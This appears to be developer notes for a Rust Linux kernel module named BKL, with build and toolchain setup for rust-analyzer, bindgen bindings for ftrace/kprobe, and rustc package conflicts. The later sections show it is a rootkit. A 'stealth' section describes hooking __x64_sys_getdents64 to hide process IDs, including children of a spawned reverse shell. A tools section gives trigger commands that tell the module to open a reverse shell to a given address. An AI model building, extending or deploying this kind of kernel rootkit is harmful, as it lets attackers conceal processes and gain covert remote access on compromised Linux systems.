### Dev helpers

```bash
sudo apt install rustup 
rustup default stable
rustup component add rust-src --toolchain stable
```


```bash
export K=/lib/modules/$(uname -r)/build
export KSCRIPTS=/lib/modules/$(uname -r)/build/scripts/
export PROJ_DIR=$HOME/BKL
```

### rust-analyzer: kernel sources

headers-пакет содержит только артефакты (libkernel.rmeta), без Rust-исходников.

```bash
export KV=$(uname -r | awk -F- '{print $1}')
export K=/lib/modules/$(uname -r)/build
export PROJ_DIR=$HOME/BKL
export KSRC=/usr/src/linux-source-$KV
export SYSROOT_SRC=$(rustup run stable rustc --print sysroot)/lib/rustlib/src/rust/library
```

```bash
sudo apt install linux-source-$KV
[ -d $KSRC/rust/kernel ] || (cd /usr/src && sudo tar xf linux-source-$KV.tar.bz2)
```

```bash
python3 $K/scripts/generate_rust_analyzer.py $KSRC $K $SYSROOT_SRC $PROJ_DIR > $PROJ_DIR/.vscode/rust-project.json
```

```bash
grep -o "\"root_module\": \"[^\"]*\"" $PROJ_DIR/.vscode/rust-project.json | grep -E "kernel/lib.rs|BKL/bkl.rs"
```

### rust-analyzer: proc-macro macros.so

готовый libmacros.so из headers собран rustc 1.75 (несовместим с RA на nightly:
"invalid metadata version"). Пересобираем из linux-source ночным rustc:

```bash
export N=$HOME/.rustup/toolchains/nightly-x86_64-unknown-linux-gnu
export PROJ_DIR=$HOME/BKL
mkdir -p $PROJ_DIR/build
$N/bin/rustc --edition 2021 --crate-type proc-macro --extern proc_macro \
    --crate-name macros /usr/src/linux-source-$KV/rust/macros/lib.rs \
    --out-dir $PROJ_DIR/build
```

--extern proc_macro (без пути) — так его передаёт и kbuild (rust/Makefile).

```bash
python3 - <<EOF2
import json
p = "$PROJ_DIR/.vscode/rust-project.json"
d = json.load(open(p))
for c in d["crates"]:
    if c["display_name"] == "macros":
        c["proc_macro_dylib_path"] = "$PROJ_DIR/build/libmacros.so"
json.dump(d, open(p, "w"), indent=4, sort_keys=True)
EOF2
```

### bindgen: генерация bindings для ftrace/kprobe

```bash
export KV=$(uname -r | awk -F- '{print $1}')
export K=/lib/modules/$(uname -r)/build
export BINDGEN=$HOME/.cargo/bin/bindgen
export BINDGEN_FLAGS="-nostdinc -D__KERNEL__ -DCC_USING_FENTRY -std=gnu11 \
  -I$K/include -I$K/arch/x86/include -I$K/arch/x86/include/generated \
  -I$K/include/generated -I$K/include/uapi \
  -I$K/arch/x86/include/uapi -I$K/arch/x86/include/generated/uapi \
  -I$K/include/generated/uapi -I$K/ubuntu/include \
  -include $K/include/linux/compiler-version.h \
  -include $K/include/linux/kconfig.h \
  -include $K/include/linux/compiler_types.h"
```

```bash
$BINDGEN bindings/wrapper.h -o src/bindings_raw.rs \
  --use-core --ctypes-prefix core::ffi --rust-target 1.75 \
  --allowlist-type ftrace_ops --allowlist-type ftrace_regs \
  --allowlist-type kprobe --allowlist-type pt_regs \
  --allowlist-var "FTRACE_OPS_FL_.*" \
  --allowlist-function ftrace_set_filter_ip \
  --allowlist-function register_ftrace_function \
  --allowlist-function unregister_ftrace_function \
  --allowlist-function register_kprobe \
  --allowlist-function unregister_kprobe \
  -- $BINDGEN_FLAGS
```

### rustc / rustup: конфликт пакетов (E0514 при сборке)

kbuild-сборка RFL-модуля требует Ubuntu-сборку rustc ровно версии ядра
(`CONFIG_RUSTC_VERSION_TEXT`, «built from a source tarball»); rustup-тулчейн
с тем же номером несовместим с .rmeta ядра (`E0514: found crate core compiled
by an incompatible version of rustc`). При этом `apt install rustup` сносит
пакет `rustc` (конфликтует).

Схема: apt rustc для kbuild + standalone rustup для тулчейнов/ИДЕ:

```bash
sudo apt install rustc                                  # /usr/bin/rustc 1.75.0 (Ubuntu)
curl -sSf https://static.rust-lang.org/rustup/dist/x86_64-unknown-linux-gnu/rustup-init -o /tmp/rustup-init
chmod +x /tmp/rustup-init && /tmp/rustup-init -y --no-modify-path --default-toolchain none
sudo ln -sf $HOME/.cargo/bin/rustup /usr/local/bin/rustup
sudo ln -sf $HOME/.cargo/bin/cargo  /usr/local/bin/cargo
```

Не создавать симлинк `rustc` в /usr/local/bin — /usr/bin/rustc должен остаться
Ubuntu-сборкой (rustup-шимы лежат в ~/.cargo/bin, в PATH не входят).

Сборка модуля: `make` (LLVM пустой -> gcc; apt-clang не понимает флаги ядра).
Результат: `target/x86_64/$(kernelrelease)/bkl.ko`.

### stealth: hidden_pids + getdents64 filter

state.rs: массив AtomicUsize (MAX_HIDDEN=512), add/remove/is_hidden/snapshot.
stealth/getdents.rs: хук __x64_sys_getdents64 -> фильтрация linux_dirent64.
  d_name @ offset 19, d_reclen @ offset 16.
  _copy_from_user/_copy_to_user (EXPORT_SYMBOL) для доступа к user_buf.
  parse_pid: d_name -> Option<usize> (только ASCII digits).

API:
  state::add(pid)     — добавить PID в скрытые
  state::remove(pid)  — убрать PID
  state::is_hidden(pid) — проверка (используется в фильтре)
  state::snapshot()   — итератор по всем скрытым PID

Для скрытия подпроцессов: вызывать state::add(child_pid) после fork
(в C-оригинале add_child_pid из spawn_revshell, здесь — state::add).

TODO: подпроцессы (task_struct children), __x64_sys_getdents (32-bit).

### tools (userspace trigger)

```bash
cd ~/BKL/tools
cargo build
sudo ~/BKL/target/debug/tools 127.0.0.1 revshell 127.0.0.1:8081
sudo ~/BKL/target/debug/tools 127.0.0.1 test 68656c6c6f
```

tools/rust-toolchain.toml: stable (icmp-socket требует edition 2024).
